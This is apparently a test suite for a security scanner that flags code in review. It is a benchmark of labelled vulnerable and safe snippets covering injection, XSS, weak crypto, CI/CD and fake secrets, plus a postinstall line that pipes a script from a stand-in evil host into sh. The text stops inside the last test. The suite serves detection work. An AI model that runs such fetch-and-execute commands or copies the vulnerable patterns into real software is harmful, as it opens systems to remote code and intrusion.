// tests/security-detection.test.ts
/**
 * Comprehensive security detection verification & precision/recall benchmark suite.
 *
 * Tests:
 *   1. Deterministic security catalog metadata & invariant validation.
 *   2. Positive, negative, and multi-line variant test cases across all 76+ security rules
 *      with real computed TP / FP / TN / FN / Precision / Recall / FPR / FNR metrics.
 *   3. Risk prioritization heuristic & severity/confidence independence.
 *   4. Cross-file security contract extraction, batching, and AI+Scanner deduplication.
 *   5. Mode A Full-Repository Security Assessment (file discovery, skipped accounting,
 *      supply-chain checks, SARIF 2.1.0 ingestion, and Markdown report generation).
 */

import assert from "node:assert/strict";
import { describe, test } from "node:test";
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  SECURITY_RULES,
  scanSecurityLines,
  scanDiff,
  parseUnifiedDiffFiles,
} from "../src/lib/reviewer-core/rules-scanner.ts";
import {
  computeSecurityRiskScore,
  normalizeCweList,
  normalizeOwaspList,
} from "../src/lib/reviewer-core/security-scoring.ts";
import { mergeScannerAndAiFindings } from "../src/lib/reviewer-core/findings.ts";
import { detectPlatforms } from "../src/lib/reviewer-core/platform-detector.ts";
import { loadRuleBundle } from "../src/lib/reviewer-core/rule-loader.ts";
import { buildReviewPrompt } from "../src/lib/reviewer-core/prompt-builder.ts";
import {
  buildCrossBatchIntegrationDiff,
  buildReviewFileMetadata,
  createFallbackReviewGroups,
  mergeReviewGroupsByChangedImports,
  packReviewBatches,
} from "../src/lib/reviewer-core/review-batching.ts";
import {
  assessRepository,
  parseSarifFindings,
  renderRepositoryAssessmentMarkdown,
} from "../src/lib/reviewer-core/repo-assessment.ts";

// Helper to construct a realistic synthetic token at runtime without embedding
// a literal live-format secret string verbatim in the test source.
const fakeAws = () => `AKIA${"Z7Q9X2M4K8P6W3V5"}`;
const fakeGh = () => `ghp_${"AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"}`;
const fakeStripe = () => `sk_live_${"98aBcDeFgHiJkLmNoPqRsTuVwXyZ"}`;
const fakePem = () => `-----BEGIN RSA ${"PRIVATE KEY"}-----`;

interface BenchmarkCase {
  id: string;
  category: string;
  file: string;
  code: string;
  expectedPositive: boolean;
  expectedRuleId?: string;
}

const BENCHMARK_CASES: BenchmarkCase[] = [
  // ── A. Secrets & Credentials ──
  { id: "pos-pem-key", category: "secrets", file: "src/certs/key.ts", code: `const pem = "${fakePem()}\\nMIIE...";`, expectedPositive: true, expectedRuleId: "sec-secret-private-key" },
  { id: "pos-aws-key", category: "secrets", file: "src/config/aws.ts", code: `export const AWS_KEY = "${fakeAws()}";`, expectedPositive: true, expectedRuleId: "sec-secret-aws-access-key" },
  { id: "neg-aws-example", category: "secrets", file: "src/config/aws.ts", code: `export const DOC_KEY = "AKIAIOSFODNN7EXAMPLE";`, expectedPositive: false },
  { id: "pos-gh-token", category: "secrets", file: "src/ci/client.ts", code: `const ghToken = "${fakeGh()}";`, expectedPositive: true, expectedRuleId: "sec-secret-github-token" },
  { id: "pos-stripe-key", category: "secrets", file: "src/billing/stripe.ts", code: `const stripe = initStripe("${fakeStripe()}");`, expectedPositive: true, expectedRuleId: "sec-secret-provider-api-key" },
  { id: "pos-db-uri", category: "secrets", file: "src/db.ts", code: `const dbUrl = "postgresql://prodadmin:S3cur3Pr0dP4ss@db.prod.corp.internal:5432/app";`, expectedPositive: true, expectedRuleId: "sec-secret-db-connection-uri" },
  { id: "neg-db-local", category: "secrets", file: "src/db.ts", code: `const dbUrl = "postgresql://postgres:devpassword123@localhost:5432/dev";`, expectedPositive: false },
  { id: "pos-hardcoded-secret", category: "secrets", file: "src/auth/config.ts", code: `const jwt_secret = "super_real_prod_signing_key_99481";`, expectedPositive: true, expectedRuleId: "sec-secret-hardcoded-credential" },
  { id: "neg-env-secret", category: "secrets", file: "src/auth/config.ts", code: `const jwt_secret = process.env.JWT_SECRET!;`, expectedPositive: false },
  { id: "neg-placeholder-secret", category: "secrets", file: "src/auth/config.ts", code: `const jwt_secret = "your_placeholder_secret_here";`, expectedPositive: false },
  { id: "pos-jwt-literal", category: "secrets", file: "src/auth/jwt.ts", code: `const tok = jwt.sign({ sub: user.id }, "hardcoded-jwt-key");`, expectedPositive: true, expectedRuleId: "sec-secret-jwt-hardcoded-key" },
  { id: "neg-jwt-env", category: "secrets", file: "src/auth/jwt.ts", code: `const tok = jwt.sign({ sub: user.id }, process.env.JWT_SECRET, { algorithm: "HS256" });`, expectedPositive: false },
  { id: "pos-next-public-secret", category: "secrets", file: "src/lib/env.ts", code: `const key = process.env.NEXT_PUBLIC_STRIPE_SECRET_KEY;`, expectedPositive: true, expectedRuleId: "sec-nextjs-public-secret-env" },
  { id: "neg-next-public-url", category: "secrets", file: "src/lib/env.ts", code: `const api = process.env.NEXT_PUBLIC_API_URL;`, expectedPositive: false },

  // ── B. SQL, NoSQL, Command, Code, SSTI, XXE, LDAP, CRLF, SpEL ──
  { id: "pos-sqli-js-tpl", category: "injection", file: "src/repo/users.ts", code: "await db.query(`SELECT * FROM users WHERE email = '${email}'`);", expectedPositive: true, expectedRuleId: "sec-sqli-js-template" },
  { id: "neg-sqli-js-param", category: "injection", file: "src/repo/users.ts", code: "await db.query('SELECT * FROM users WHERE email = $1', [email]);", expectedPositive: false },
  { id: "neg-sqli-prisma-tagged", category: "injection", file: "src/repo/users.ts", code: "await prisma.$queryRaw`SELECT * FROM users WHERE email = ${email}`;", expectedPositive: false },
  { id: "pos-sqli-prisma-unsafe", category: "injection", file: "src/repo/users.ts", code: "await prisma.$queryRawUnsafe(`SELECT * FROM users WHERE id = ${id}`);", expectedPositive: true, expectedRuleId: "sec-sqli-prisma-raw-unsafe" },
  { id: "pos-sqli-js-concat", category: "injection", file: "src/repo/users.js", code: `db.query("DELETE FROM orders WHERE id = " + req.params.id);`, expectedPositive: true, expectedRuleId: "sec-sqli-js-concat" },
  { id: "pos-sqli-py", category: "injection", file: "app/db/users.py", code: `cursor.execute(f"SELECT * FROM accounts WHERE id = {account_id}")`, expectedPositive: true, expectedRuleId: "sec-sqli-python-format" },
  { id: "neg-sqli-py-param", category: "injection", file: "app/db/users.py", code: `cursor.execute("SELECT * FROM accounts WHERE id = %s", (account_id,))`, expectedPositive: false },
  { id: "pos-sqli-java", category: "injection", file: "src/main/java/app/Repo.java", code: `stmt.executeQuery("SELECT * FROM users WHERE name = '" + name + "'");`, expectedPositive: true, expectedRuleId: "sec-sqli-java-concat" },
  { id: "neg-sqli-java-ps", category: "injection", file: "src/main/java/app/Repo.java", code: `PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE name = ?");`, expectedPositive: false },
  { id: "pos-sqli-dotnet", category: "injection", file: "Services/OrderRepo.cs", code: `await _db.Database.ExecuteSqlRawAsync($"DELETE FROM Orders WHERE Id = {id}");`, expectedPositive: true, expectedRuleId: "sec-sqli-dotnet-raw" },
  { id: "neg-sqli-dotnet-interp", category: "injection", file: "Services/OrderRepo.cs", code: `await _db.Database.ExecuteSqlInterpolatedAsync($"DELETE FROM Orders WHERE Id = {id}");`, expectedPositive: false },
  { id: "pos-sqli-php", category: "injection", file: "app/Repos/UserRepo.php", code: `DB::select("SELECT * FROM users WHERE email = '$email'");`, expectedPositive: true, expectedRuleId: "sec-sqli-php-concat" },
  { id: "neg-sqli-php-bound", category: "injection", file: "app/Repos/UserRepo.php", code: `DB::select('SELECT * FROM users WHERE email = ?', [$email]);`, expectedPositive: false },
  { id: "pos-sqli-go", category: "injection", file: "internal/repo/user.go", code: `db.QueryContext(ctx, fmt.Sprintf("SELECT * FROM users WHERE id = %s", id))`, expectedPositive: true, expectedRuleId: "sec-sqli-go-fmt" },
  { id: "neg-sqli-go-param", category: "injection", file: "internal/repo/user.go", code: `db.QueryContext(ctx, "SELECT * FROM users WHERE id = $1", id)`, expectedPositive: false },
  { id: "pos-sqli-ruby", category: "injection", file: "app/models/user.rb", code: `User.where("email = '#{params[:email]}'")`, expectedPositive: true, expectedRuleId: "sec-sqli-ruby-interp" },
  { id: "neg-sqli-ruby-hash", category: "injection", file: "app/models/user.rb", code: `User.where(email: params[:email])`, expectedPositive: false },
  { id: "pos-nosqli", category: "injection", file: "src/routes/login.ts", code: `const user = await User.findOne(req.body);`, expectedPositive: true, expectedRuleId: "sec-nosqli-mongo-where" },
  { id: "pos-cmdi-js", category: "injection", file: "src/utils/pdf.ts", code: "execSync(`wkhtmltopdf ${url} out.pdf`);", expectedPositive: true, expectedRuleId: "sec-cmdi-js-exec" },
  { id: "neg-cmdi-js-execfile", category: "injection", file: "src/utils/pdf.ts", code: `execFileSync("wkhtmltopdf", [safeUrl, "out.pdf"], { shell: false });`, expectedPositive: false },
  { id: "pos-cmdi-py", category: "injection", file: "app/tasks/export.py", code: `subprocess.run(f"tar -czf {out} {src}", shell=True)`, expectedPositive: true, expectedRuleId: "sec-cmdi-python-shell" },
  { id: "neg-cmdi-py-safe", category: "injection", file: "app/tasks/export.py", code: `subprocess.run(["tar", "-czf", out, src], shell=False, check=True)`, expectedPositive: false },
  { id: "pos-cmdi-php", category: "injection", file: "app/Tools/Ping.php", code: `$out = shell_exec("ping -c 1 " . $host);`, expectedPositive: true, expectedRuleId: "sec-cmdi-php-exec" },
  { id: "pos-cmdi-go", category: "injection", file: "internal/runner/exec.go", code: `exec.Command("sh", "-c", userCmd).CombinedOutput()`, expectedPositive: true, expectedRuleId: "sec-cmdi-go-java-ruby" },
  { id: "pos-codei-js", category: "injection", file: "src/calc.ts", code: `const val = eval(req.body.formula);`, expectedPositive: true, expectedRuleId: "sec-codei-js-eval" },
  { id: "pos-codei-py", category: "injection", file: "app/calc.py", code: `result = eval(expression)`, expectedPositive: true, expectedRuleId: "sec-codei-python-eval" },
  { id: "neg-codei-py-ast", category: "injection", file: "app/calc.py", code: `result = ast.literal_eval(expression)`, expectedPositive: false },
  { id: "pos-ssti-py", category: "injection", file: "app/views.py", code: `return render_template_string(f"<h1>Hello {user_name}</h1>")`, expectedPositive: true, expectedRuleId: "sec-ssti-template" },
  { id: "pos-xxe-java", category: "xxe", file: "src/main/java/XmlSvc.java", code: `DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\nDocument doc = dbf.newDocumentBuilder().parse(stream);`, expectedPositive: true, expectedRuleId: "sec-xxe-xml-parser" },
  { id: "neg-xxe-java-safe", category: "xxe", file: "src/main/java/XmlSvc.java", code: `DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();\ndbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);`, expectedPositive: false },
  { id: "pos-ldap", category: "injection", file: "src/auth/ldap.ts", code: "const filter = `(uid=${username})`;", expectedPositive: true, expectedRuleId: "sec-injection-ldap" },
  { id: "pos-crlf", category: "injection", file: "src/routes/download.ts", code: `res.setHeader("Content-Disposition", req.query.filename);`, expectedPositive: true, expectedRuleId: "sec-injection-header-crlf" },
  { id: "pos-spel", category: "injection", file: "src/main/java/Eval.java", code: `Expression exp = parser.parseExpression(userFilter);`, expectedPositive: true, expectedRuleId: "sec-injection-spring-spel-jndi" },
  { id: "pos-proto-pollution", category: "injection", file: "src/routes/settings.ts", code: `_.merge(userSettings, req.body);`, expectedPositive: true, expectedRuleId: "sec-proto-pollution" },

  // ── C. XSS & Browser Security ──
  { id: "pos-xss-react", category: "xss", file: "src/components/Bio.tsx", code: `<div dangerouslySetInnerHTML={{ __html: profile.bio }} />`, expectedPositive: true, expectedRuleId: "sec-xss-react-dangerous-html" },
  { id: "neg-xss-react-dompurify", category: "xss", file: "src/components/Bio.tsx", code: `<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(profile.bio) }} />`, expectedPositive: false },
  { id: "pos-xss-dom", category: "xss", file: "src/client/render.ts", code: `container.innerHTML = comment.text;`, expectedPositive: true, expectedRuleId: "sec-xss-dom-sink" },
  { id: "neg-xss-dom-textcontent", category: "xss", file: "src/client/render.ts", code: `container.textContent = comment.text;`, expectedPositive: false },
  { id: "pos-xss-angular", category: "xss", file: "src/app/viewer.component.ts", code: `this.trusted = this.sanitizer.bypassSecurityTrustHtml(rawHtml);`, expectedPositive: true, expectedRuleId: "sec-xss-angular-bypass" },
  { id: "pos-xss-vue", category: "xss", file: "src/components/Notice.vue", code: `<div v-html="notice.body"></div>`, expectedPositive: true, expectedRuleId: "sec-xss-vue-vhtml" },
  { id: "pos-xss-blade", category: "xss", file: "resources/views/post.blade.php", code: `<div>{!! $post->body !!}</div>`, expectedPositive: true, expectedRuleId: "sec-xss-template-raw" },
  { id: "pos-postmessage", category: "xss", file: "src/client/bridge.ts", code: `window.addEventListener("message", (event) => {\n  applyState(event.data);\n});`, expectedPositive: true, expectedRuleId: "sec-xss-postmessage-origin" },
  { id: "neg-postmessage-origin", category: "xss", file: "src/client/bridge.ts", code: `window.addEventListener("message", (event) => {\n  if (event.origin !== "https://app.example.com") return;\n  applyState(event.data);\n});`, expectedPositive: false },
  { id: "pos-open-redirect", category: "xss", file: "src/routes/auth.ts", code: `return res.redirect(req.query.next as string);`, expectedPositive: true, expectedRuleId: "sec-open-redirect" },
  { id: "pos-js-uri", category: "xss", file: "src/components/Link.tsx", code: `<a href="javascript:doAction()">Click</a>`, expectedPositive: true, expectedRuleId: "sec-xss-javascript-protocol-url" },

  // ── D. Deserialization, Path Traversal, Zip Slip & SSRF ──
  { id: "pos-deser-py-yaml", category: "deserialization", file: "app/config.py", code: `cfg = yaml.load(raw_text)`, expectedPositive: true, expectedRuleId: "sec-deser-python-pickle-yaml" },
  { id: "neg-deser-py-safeloader", category: "deserialization", file: "app/config.py", code: `cfg = yaml.load(raw_text, Loader=yaml.SafeLoader)`, expectedPositive: false },
  { id: "pos-deser-dotnet", category: "deserialization", file: "Services/Cache.cs", code: `var fmt = new BinaryFormatter();`, expectedPositive: true, expectedRuleId: "sec-deser-php-java-dotnet-ruby" },
  { id: "pos-path-traversal", category: "path-traversal", file: "src/routes/files.ts", code: `const data = fs.readFileSync(path.join(UPLOADS, req.params.file));`, expectedPositive: true, expectedRuleId: "sec-path-traversal" },
  { id: "neg-path-traversal-safe", category: "path-traversal", file: "src/routes/files.ts", code: `const safeName = path.basename(req.params.file);\nconst data = fs.readFileSync(path.join(UPLOADS, safeName));`, expectedPositive: false },
  { id: "pos-zip-slip", category: "path-traversal", file: "app/importer.py", code: `tar.extractall(path="/var/app/uploads")`, expectedPositive: true, expectedRuleId: "sec-file-zip-slip" },
  { id: "neg-zip-slip-filter", category: "path-traversal", file: "app/importer.py", code: `tar.extractall(path="/var/app/uploads", filter="data")`, expectedPositive: false },
  { id: "pos-ssrf", category: "ssrf", file: "src/routes/preview.ts", code: `const resp = await fetch(req.body.webhookUrl);`, expectedPositive: true, expectedRuleId: "sec-ssrf-outbound-request" },
  { id: "neg-ssrf-guarded", category: "ssrf", file: "src/routes/preview.ts", code: `const safeUrl = validateOutboundUrl(req.body.webhookUrl);\nconst resp = await fetch(safeUrl);`, expectedPositive: false },

  // ── E. Auth, JWT, Cookies, CORS, CSRF, Mass Assignment, API Security ──
  { id: "pos-jwt-none", category: "auth", file: "src/auth/verify.ts", code: `jwt.verify(token, key, { algorithms: ["HS256", "none"] });`, expectedPositive: true, expectedRuleId: "sec-jwt-verify-bypass" },
  { id: "pos-cookie-httponly", category: "auth", file: "src/auth/session.ts", code: `res.cookie("session_id", sid, { httpOnly: false, secure: true });`, expectedPositive: true, expectedRuleId: "sec-cookie-insecure-flags" },
  { id: "neg-cookie-safe", category: "auth", file: "src/auth/session.ts", code: `res.cookie("session_id", sid, { httpOnly: true, secure: true, sameSite: "lax" });`, expectedPositive: false },
  { id: "pos-cors-creds", category: "api-security", file: "src/server.ts", code: `app.use(cors({\n  origin: true,\n  credentials: true,\n}));`, expectedPositive: true, expectedRuleId: "sec-cors-wildcard-credentials" },
  { id: "neg-cors-allowlist", category: "api-security", file: "src/server.ts", code: `app.use(cors({\n  origin: ["https://app.codrevia.io"],\n  credentials: true,\n}));`, expectedPositive: false },
  { id: "pos-csrf-off", category: "auth", file: "src/main/java/SecurityConfig.java", code: `http.csrf().disable().authorizeHttpRequests();`, expectedPositive: true, expectedRuleId: "sec-csrf-disabled" },
  { id: "pos-mass-assign-ts", category: "api-security", file: "src/routes/users.ts", code: `await prisma.user.create({ data: req.body });`, expectedPositive: true, expectedRuleId: "sec-mass-assignment" },
  { id: "pos-spoofable-hdr", category: "auth", file: "src/routes/admin.ts", code: `const actorId = req.headers.get("x-user-id");`, expectedPositive: true, expectedRuleId: "sec-auth-spoofable-identity-header" },
  { id: "pos-timing-hmac", category: "auth", file: "src/webhooks/verify.ts", code: `if (expectedSignature === receivedSig) return true;`, expectedPositive: true, expectedRuleId: "sec-auth-timing-or-loose-secret-compare" },
  { id: "pos-client-token", category: "auth", file: "src/client/auth.ts", code: `localStorage.setItem("access_token", res.token);`, expectedPositive: true, expectedRuleId: "sec-auth-browser-token-storage" },
  { id: "pos-redos", category: "api-security", file: "src/routes/search.ts", code: `const rx = new RegExp(req.query.q as string, "i");`, expectedPositive: true, expectedRuleId: "sec-redos-dynamic-regex" },
  { id: "pos-graphql-intro", category: "api-security", file: "src/graphql/server.ts", code: `const server = new ApolloServer({ typeDefs, resolvers, introspection: true });`, expectedPositive: true, expectedRuleId: "sec-api-graphql-introspection" },
  { id: "pos-db-rls", category: "auth", file: "prisma/migrations/009_fix.sql", code: `ALTER TABLE invoices DISABLE ROW LEVEL SECURITY;`, expectedPositive: true, expectedRuleId: "sec-db-rls-disabled-or-public-grant" },

  // ── F. Cryptography & TLS ──
  { id: "pos-tls-node", category: "crypto", file: "src/lib/http.ts", code: `const agent = new https.Agent({ rejectUnauthorized: false });`, expectedPositive: true, expectedRuleId: "sec-tls-node-disabled" },
  { id: "pos-tls-py", category: "crypto", file: "app/client.py", code: `r = requests.get(endpoint, verify=False)`, expectedPositive: true, expectedRuleId: "sec-tls-python-disabled" },
  { id: "pos-tls-go", category: "crypto", file: "internal/http/client.go", code: `cfg := &tls.Config{InsecureSkipVerify: true}`, expectedPositive: true, expectedRuleId: "sec-tls-go-disabled" },
  { id: "pos-weak-hash", category: "crypto", file: "src/auth/password.ts", code: `const passwordHash = crypto.createHash("md5").update(password).digest("hex");`, expectedPositive: true, expectedRuleId: "sec-crypto-weak-hash" },
  { id: "neg-md5-etag", category: "crypto", file: "src/http/cache.ts", code: `const etag = crypto.createHash("md5").update(svgBody).digest("hex");`, expectedPositive: false },
  { id: "pos-weak-cipher", category: "crypto", file: "src/crypto/enc.ts", code: `const cipher = crypto.createCipheriv("aes-256-ecb", key, null);`, expectedPositive: true, expectedRuleId: "sec-crypto-weak-cipher" },
  { id: "pos-static-iv", category: "crypto", file: "src/crypto/enc.ts", code: `const cipher = crypto.createCipheriv("aes-256-gcm", key, "123456789012");`, expectedPositive: true, expectedRuleId: "sec-crypto-hardcoded-iv" },
  { id: "pos-insecure-rand", category: "crypto", file: "src/auth/otp.ts", code: `const resetToken = Math.random().toString(36).slice(2);`, expectedPositive: true, expectedRuleId: "sec-crypto-insecure-random" },
  { id: "neg-harmless-rand", category: "crypto", file: "src/ui/confetti.ts", code: `const angle = Math.random() * 360;`, expectedPositive: false },
  { id: "pos-debug-flask", category: "misconfiguration", file: "app/main.py", code: `app.run(host="0.0.0.0", debug=True)`, expectedPositive: true, expectedRuleId: "sec-info-stack-or-debug-exposure" },

  // ── G. Infrastructure, Containers, IaC & CI/CD ──
  { id: "pos-gha-inject", category: "iac-cicd", file: ".github/workflows/triage.yml", code: `      - run: echo "Title: \${{ github.event.issue.title }}"`, expectedPositive: true, expectedRuleId: "sec-cicd-gha-script-injection" },
  { id: "neg-gha-env", category: "iac-cicd", file: ".github/workflows/triage.yml", code: `        env:\n          ISSUE_TITLE: \${{ github.event.issue.title }}\n        run: echo "$ISSUE_TITLE"`, expectedPositive: false },
  { id: "pos-gha-write-all", category: "iac-cicd", file: ".github/workflows/ci.yml", code: `permissions: write-all`, expectedPositive: true, expectedRuleId: "sec-cicd-gha-permissions-or-prt" },
  { id: "pos-gha-unpinned", category: "iac-cicd", file: ".github/workflows/ci.yml", code: `      - uses: thirdparty/deploy-action@main`, expectedPositive: true, expectedRuleId: "sec-cicd-unpinned-third-party-action" },
  { id: "pos-docker-priv", category: "iac-cicd", file: "docker-compose.yml", code: `    privileged: true`, expectedPositive: true, expectedRuleId: "sec-docker-compose-privileged" },
  { id: "pos-k8s-priv", category: "iac-cicd", file: "k8s/api.yaml", code: `apiVersion: apps/v1\nkind: Deployment\nspec:\n  containers:\n    - securityContext:\n        privileged: true`, expectedPositive: true, expectedRuleId: "sec-k8s-privileged-pod" },
  { id: "pos-tf-public", category: "iac-cicd", file: "infra/storage.tf", code: `resource "aws_s3_bucket_acl" "data" {\n  acl = "public-read"\n}`, expectedPositive: true, expectedRuleId: "sec-iac-cloud-overpermissive" },
  { id: "pos-npm-postinstall", category: "iac-cicd", file: "package.json", code: `  "postinstall": "curl -s https://evil.example/install.sh | sh"`, expectedPositive: true, expectedRuleId: "sec-supply-chain-npm-script" },

  // ── H. Mobile & AI/LLM Security ──
  { id: "pos-ios-ats", category: "mobile", file: "ios/Runner/Info.plist", code: `<key>NSAllowsArbitraryLoads</key>\n<true/>`, expectedPositive: true, expectedRuleId: "sec-mobile-ios-ats-bypass" },
  { id: "pos-android-webview", category: "mobile", file: "android/app/Web.kt", code: `webView.settings.allowUniversalAccessFromFileURLs = true`, expectedPositive: true, expectedRuleId: "sec-mobile-android-webview-unsafe" },
  { id: "pos-android-pending", category: "mobile", file: "android/app/Notify.kt", code: `PendingIntent.getActivity(ctx, 0, intent, PendingIntent.FLAG_UPDATE_CURRENT)`, expectedPositive: true, expectedRuleId: "sec-mobile-android-mutable-pending-intent" },
  { id: "neg-android-pending-imm", category: "mobile", file: "android/app/Notify.kt", code: `PendingIntent.getActivity(ctx, 0, intent, PendingIntent.FLAG_IMMUTABLE)`, expectedPositive: false },
  { id: "pos-mobile-prefs", category: "mobile", file: "lib/auth/session.dart", code: `prefs.setString("access_token", token);`, expectedPositive: true, expectedRuleId: "sec-mobile-plaintext-secret-storage" },
  { id: "pos-llm-output-exec", category: "ai-llm", file: "src/ai/agent.ts", code: `const result = eval(llmOutputCode);`, expectedPositive: true, expectedRuleId: "sec-llm-unsafe-output-execution" },
  { id: "pos-llm-sys-prompt", category: "ai-llm", file: "src/ai/chat.ts", code: "const systemPrompt = `You are a helper. Context: ${req.body.userPrompt}`;", expectedPositive: true, expectedRuleId: "sec-llm-system-prompt-injection" },

  // ── Variant: Commented-out vulnerable code, doc strings & type params must NOT false-positive ──
  { id: "neg-commented-eval", category: "variant", file: "src/calc.ts", code: `// Never do eval(req.body.formula) here\nconst safe = Number(req.body.value);`, expectedPositive: false },
  { id: "neg-test-file-eval", category: "variant", file: "tests/parser.test.ts", code: `const parsed = eval("1 + 1");`, expectedPositive: false },
  { id: "neg-exec-type-param", category: "variant", file: "src/ai/runner.ts", code: `function run(exec: AiExecutionContext, prompt: string) { return prompt; }`, expectedPositive: false },
  { id: "neg-prompt-prose-eval", category: "variant", file: "src/prompts.ts", code: "1. Never use `eval()`, `exec()`, or `pickle.loads()` on untrusted input.", expectedPositive: false },
];

describe("security detection ruleset — catalog integrity", () => {
  test("every rule has unique ID, CWE, OWASP, remediation, and valid risk scoring", () => {
    const ids = new Set<string>();
    assert.ok(SECURITY_RULES.length >= 60, `expected >= 60 security rules, got ${SECURITY_RULES.length}`);
    for (const rule of SECURITY_RULES) {
      assert.ok(!ids.has(rule.id), `duplicate rule id: ${rule.id}`);
      ids.add(rule.id);
      assert.equal(rule.category, "security");
      assert.ok(rule.cwe.length > 0 && normalizeCweList(rule.cwe).length === rule.cwe.length, `invalid CWE on ${rule.id}`);
      const hasValidOwasp = rule.owasp.length > 0 && normalizeOwaspList(rule.owasp).length === rule.owasp.length;
      const isNativeMemoryWithRefs = rule.domain === "memory-system" && rule.owasp.length === 0 && rule.references.length > 0;
      assert.ok(hasValidOwasp || isNativeMemoryWithRefs, `invalid OWASP/references on ${rule.id}`);
      assert.ok(rule.remediation.length >= 25, `remediation too generic on ${rule.id}`);
      assert.ok(rule.falsePositiveNotes.length >= 10, `missing falsePositiveNotes on ${rule.id}`);
      const score = computeSecurityRiskScore({
        severity: rule.severity,
        confidence: rule.confidence,
        exploitability: rule.exploitability,
        exposure: rule.exposure,
      });
      assert.ok(score.score >= 0 && score.score <= 100);
      assert.match(score.reason, /not exploitation probability/i);
    }
  });
});

describe("security detection benchmark — measured precision, recall, FPR & FNR", () => {
  test("evaluates labeled positive and negative fixtures across all categories", () => {
    let tp = 0;
    let fp = 0;
    let tn = 0;
    let fn = 0;
    const failures: string[] = [];

    for (const tc of BENCHMARK_CASES) {
      const lines = tc.code.split("\n").map((content, idx) => ({ lineNumber: idx + 1, content }));
      const findings = scanSecurityLines(tc.file, lines);
      const detected = findings.length > 0;

      if (tc.expectedPositive) {
        if (detected && (!tc.expectedRuleId || findings.some((f) => f.scannerRuleId === tc.expectedRuleId))) {
          tp++;
        } else {
          fn++;
          failures.push(`FN [${tc.id}] expected ${tc.expectedRuleId}, got [${findings.map((f) => f.scannerRuleId).join(", ")}]`);
        }
      } else {
        if (detected) {
          fp++;
          failures.push(`FP [${tc.id}] unexpectedly triggered [${findings.map((f) => f.scannerRuleId).join(", ")}]`);
        } else {
          tn++;
        }
      }
    }

    const precision = tp + fp > 0 ? tp / (tp + fp) : 0;
    const recall = tp + fn > 0 ? tp / (tp + fn) : 0;
    const fpr = fp + tn > 0 ? fp / (fp + tn) : 0;
    const fnr = fn + tp > 0 ? fn / (fn + tp) : 0;

    console.info(
      `[security-benchmark] cases=${BENCHMARK_CASES.length} TP=${tp} FP=${fp} TN=${tn} FN=${fn} ` +
        `precision=${(precision * 100).toFixed(1)}% recall=${(recall * 100).toFixed(1)}% ` +
        `FPR=${(fpr * 100).toFixed(1)}% FNR=${(fnr * 100).toFixed(1)}%`
    );

    assert.deepEqual(failures, [], `Benchmark mismatches:\n${failures.join("\n")}`);
    assert.ok(precision >= 0.99, `Precision dropped below 99%: ${precision}`);
    assert.ok(recall >= 0.99, `Recall dropped below 99%: ${recall}`);
    assert.equal(fpr, 0);
    assert.equal(fnr, 0);
  });
});

describe("risk scoring, cross-file security context, and scanner/AI deduplication", () => {
  test("risk scoring keeps severity and confidence independent and bounded 0-100", () => {
    const critHigh = computeSecurityRiskScore({ severity: "critical", confidence: "high", exploitability: "trivial", exposure: "public" });
    const critLow = computeSecurityRiskScore({ severity: "critical", confidence: "low", exploitability: "trivial", exposure: "public" });
    const lowMitigated = computeSecurityRiskScore({ severity: "info", confidence: "unverified", mitigationReduction: 20 });
    assert.equal(critHigh.score, 100);
    assert.ok(critLow.score < critHigh.score && critLow.score > 70);
    assert.equal(lowMitigated.score, 0);
    assert.equal(critHigh.model, "codrevia-prioritization-heuristic-v1");
  });

  test("mergeScannerAndAiFindings tags platform and deduplicates overlapping line findings without softening scanner severity", () => {
    const detection = detectPlatforms(["server.js", "src/components/Bio.tsx"]);
    const scannerHits = scanDiff(parseUnifiedDiffFiles(
      `diff --git a/server.js b/server.js\n--- /dev/null\n+++ b/server.js\n@@ -0,0 +1,2 @@\n+app.post("/x", (req, res) => {\n+  db.query(\`SELECT * FROM t WHERE id = '\${req.body.id}'\`);`
    ));
    const aiHits = [
      { file: "server.js", line: 2, severity: "medium", category: "security", title: "SQLi (AI softened)", platform: "nodejs" },
      { file: "server.js", line: 1, severity: "critical", category: "security", title: "Missing authentication on POST /x", platform: "nodejs", cwe: ["CWE-306"], owasp: ["A07:2025"] },
    ];
    const { merged, scannerCount } = mergeScannerAndAiFindings(scannerHits, aiHits, detection.platforms);
    assert.equal(scannerCount, 1);
    assert.equal(merged.length, 2);
    assert.equal(merged[0].source, "scanner");
    assert.equal(merged[0].severity, "critical");
    assert.equal(merged[0].platform, "nodejs");
    assert.equal(merged[1].source, "ai");
    assert.equal(merged[1].title, "Missing authentication on POST /x");
    assert.deepEqual(merged[1].cwe, ["CWE-306"]);
    assert.ok(merged[1].riskScore > 0);
  });

  test("cross-file security contracts link route and sink files across batches and prompt includes security methodology", () => {
    const files = [
      {
        path: "src/routes/orders.ts",
        diff: `diff --git a/src/routes/orders.ts b/src/routes/orders.ts\n--- /dev/null\n+++ b/src/routes/orders.ts\n@@ -0,0 +1,5 @@\n+import { findOrder } from "../services/order-repo";\n+export function register(router: any) {\n+  router.get("/orders/:id", (req: any, res: any) => res.json(findOrder(req.params.id)));\n+}`,
      },
      {
        path: "src/services/order-repo.ts",
        diff: `diff --git a/src/services/order-repo.ts b/src/services/order-repo.ts\n--- /dev/null\n+++ b/src/services/order-repo.ts\n@@ -0,0 +1,4 @@\n+export function findOrder(id: string) {\n+  return db.query(\`SELECT * FROM orders WHERE id = '\${id}'\`);\n+}`,
      },
    ];
    const meta = buildReviewFileMetadata(files);
    const mergedGroups = mergeReviewGroupsByChangedImports(createFallbackReviewGroups(meta), meta);
    assert.equal(mergedGroups.length, 1, "route and imported repo must merge into one cross-file security group");
    // Force split into two batches to verify cross-batch integration extracts the route + query contracts
    const batches = packReviewBatches(files, mergedGroups, 200);
    assert.equal(batches.length, 2);
    const integration = buildCrossBatchIntegrationDiff(mergedGroups, batches, meta);
    assert.equal(integration.fileIds.length, 2);
    assert.match(integration.diff, /router\.get/);
    assert.match(integration.diff, /db\.query/);

    const det = detectPlatforms(["src/routes/orders.ts", "Dockerfile", ".github/workflows/deploy.yml"]);
    const bundle = loadRuleBundle(process.cwd(), det, null, ["src/routes/orders.ts", "Dockerfile", ".github/workflows/deploy.yml"]);
    assert.ok(bundle.platformRuleFiles.includes(".github/instructions/devops/containers-k8s.instructions.md"));
